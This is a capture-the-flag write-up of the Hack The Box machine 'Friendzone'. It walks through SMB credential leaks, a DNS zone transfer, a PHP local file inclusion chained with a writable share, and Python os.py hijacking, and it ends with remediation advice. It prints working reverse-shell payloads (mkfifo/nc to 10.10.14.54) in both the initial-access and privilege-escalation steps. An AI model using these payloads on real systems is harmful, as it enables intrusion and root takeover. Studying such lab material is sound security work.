# Hack The Box — Friendzone

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux
**Target IP:** 10.10.10.123
**Skills:** SMB share/credential enumeration, DNS zone transfer (AXFR) subdomain disclosure, PHP Local File Inclusion (LFI) chained with an SMB-writable share for RCE, Python library-hijacking privilege escalation (`os.py`)
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Friendzone is built almost entirely around enumeration depth rather than a single hard exploit: SMB shares leak a plaintext credential, DNS zone transfers against two different domains reveal a long list of otherwise-invisible subdomains, and one of those subdomains hosts a login-gated page with an LFI bug. Because the box also exposes an SMB share the web server can read from, the LFI is turned into full remote code execution simply by writing a PHP payload to that share and including it through the vulnerable parameter. Privilege escalation is a classic Python library-hijacking trick: a root-run script imports the standard `os` module, and the real `os.py` file is writable by the low-privileged user.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 21 | FTP |
| 22 | SSH |
| 53 | DNS |
| 80 | Apache httpd 2.4.29 |
| 139 | netbios-ssn |
| 443 | Apache httpd 2.4.29 (TLS) |
| 445 | SMB |

The hostname `friendzone.red` is noted from the service banners/certificate and added to `/etc/hosts`.

### SMB enumeration
```bash
smbclient -N -L //10.10.10.123
smbmap -H friendzone.htb
```
This reveals several shares, with **read access to `general`** and **read/write access to `development`**. A comment on the shares indicates they're all rooted at `/etc/` on the filesystem (i.e. `/etc/Files`) — a detail that matters later, since it tells us exactly what filesystem path a file written to the `development` share will actually live at. The `general` share contains `creds.txt`:
```
creds : admin : WORKWORKHhallelujah@#
```

### Web enumeration
`friendzone.red` on port 80 offers little, but points to a second domain, `friendzoneportal.red`; directory brute-forcing both turns up only decoy/troll paths (`/wordpress`, `robots.txt`). Port 443 shows a joke GIF, but brute-forcing it finds `/admin` and `/js`; the page source also contains a commented-out reference to `/js/js/`, which when visited returns a long string that turns out to be a hint pointing toward DNS zone transfers rather than a credential or path itself.

### DNS zone transfer
```bash
dig axfr friendzone.red @10.10.10.123
dig axfr friendzoneportal.red @10.10.10.123
```
As with other boxes where this technique applies, an AXFR request is meant to be restricted to trusted secondary name servers; here it's answered for any client, dumping the server's full subdomain list for **both** domains at once:
```
friendzone.red
administrator1.friendzone.red
hr.friendzone.red
uploads.friendzone.red
friendzoneportal.red
admin.friendzoneportal.red
files.friendzoneportal.red
imports.friendzoneportal.red
vpn.friendzoneportal.red
```
All of these are added to `/etc/hosts`, and `aquatone` is used to screenshot each one in bulk (`cat hosts.out | aquatone`) rather than visiting each manually — efficient given how many subdomains surfaced at once. Of the results, two login pages stand out: `admin.friendzoneportal.red` (the SMB credential works here but leads nowhere useful) and **`administrator1.friendzone.red`**, which is the one worth pursuing.

Logging into `administrator1.friendzone.red` with the SMB-sourced credential succeeds and points to `/dashboard.php`. The page itself behaves like unfinished/test code, eventually revealing (through trial and the page's own sloppy instructional text) that it expects `image_id` and `pagename` parameters:
```
https://administrator1.friendzone.red/dashboard.php?image_id=a.jpg&pagename=timestamp
```
Directory brute-forcing with a `.php` extension confirms the page set: `/images`, `/login.php`, `/dashboard.php`, `/timestamp.php`.

## Initial Access

**Technique: PHP Local File Inclusion (`pagename` parameter) combined with an SMB-writable share to achieve RCE**

Two attacker-controllable parameters on an "include a page" style feature is a strong LFI signal on its own. The application's actual logic (confirmed in several public analyses of this box by reading the page's own source via a `php://filter/convert.base64-encode` LFI read) turns out to be a classic unsafe `include()` pattern — roughly `include($_GET['pagename'] . ".php")` — which explains two things at once: why simple values like `pagename=timestamp` work (it includes `timestamp.php` in the current directory), and why the file later written to the SMB share has to be named **without** a `.php` extension — the application appends `.php` itself, so the uploaded file must be named `rev` so that `rev.php` is what actually gets included.

Since the `development` SMB share is both writable and known (from the share comments) to be rooted at `/etc/Development`, a PHP reverse shell is uploaded there directly rather than needing any separate upload endpoint on the web app itself:
```php
<?php
system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.54 1337 >/tmp/f');
?>
```
```bash
smbclient //friendzone.htb/development -U ""
put rev.php
```
With the file in place on disk, the LFI is used to include it directly by filesystem path:
```
https://administrator1.friendzone.red/dashboard.php?image_id=1.jpg&pagename=/etc/Development/rev
```
Because `pagename` is inserted straight into a filesystem `include()` call with no path or extension validation, supplying an absolute path entirely escapes whatever directory the application intended to restrict inclusion to — the `.php` the application appends still resolves correctly against the uploaded `rev.php`, and PHP executes the uploaded shell code in the context of the web server.
```bash
nc -lnvp 1337
```
This returns a shell as `www-data`.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: Python standard-library module hijacking (`os.py`) abused by a root-run cron/scheduled script**

Browsing `/var/www` as `www-data` turns up `mysql_data.conf`, containing a second set of credentials:
```
creds : friend : Agpyu12!0.213$
```
This password works directly for SSH as the `friend` user. Running `pspy` (a tool for observing process activity without needing elevated privileges, by polling `/proc`) on the box reveals that **root periodically executes `/opt/server_admin/reporter.py`**. Reading that script shows it begins with a plain `import os` — Python's standard library module for OS-level operations (file paths, environment variables, process control, etc.).

The vulnerability is in *where* Python resolves that import from: checking the actual `os.py` file on disk (commonly at `/usr/lib/python2.7/os.py` on this box's Python 2 install) shows it's **writable by the `friend` user** — a serious misconfiguration, since this is the real standard-library module every Python script on the system implicitly trusts and imports. Because Python resolves `import os` by searching its module path and loading whatever file it finds there, there is no cryptographic or integrity check tying that file to anything "official" — whoever can write to it controls what every script on the box gets when it imports `os`, including scripts run as root.

Appending a reverse-shell trigger to the bottom of the legitimate `os.py` (rather than replacing it, so normal imports elsewhere on the system continue to behave as expected and don't immediately break and draw attention):
```python
import os
os.system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.54 9001 >/tmp/f')
```
```bash
nc -lnvp 9001
```
The next time cron (or whatever scheduler root uses) runs `reporter.py`, its `import os` statement loads the now-modified file, executing the appended payload with root's privileges.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Plaintext credentials in an SMB share | Password stored in a readable `creds.txt` on a share with no access restriction | Never store credentials in plaintext on network shares; restrict share access to the minimum required accounts |
| DNS zone transfer (AXFR) allowed to any client | Authoritative server answered AXFR requests from untrusted clients for two separate zones | Restrict zone transfers to explicitly trusted secondary DNS servers |
| Local File Inclusion in `dashboard.php` | `pagename` parameter passed directly into a filesystem `include()` call with no path/extension sanitization | Never build an include/require path from user input; if dynamic page selection is required, map input against a strict allow-list of known page identifiers |
| SMB-writable directory reachable by the web application's include path | Low-privilege/anonymous SMB write access existed on a share that the web server could also execute code from | Separate file storage shares from anything the web application can include or execute; disable anonymous/unauthenticated SMB write access |
| World/user-writable Python standard-library file (`os.py`) | A core interpreter module was writable by a non-root account | Ensure standard library and system-wide Python installation files are owned by and writable only by root; avoid running privileged scheduled scripts in environments where any part of the Python module search path is user-writable |

## Tools Used
- Nmap
- smbclient / smbmap
- Gobuster/dirb (directory brute-forcing)
- dig (DNS zone transfer)
- Aquatone (bulk subdomain screenshotting)
- Netcat
- pspy
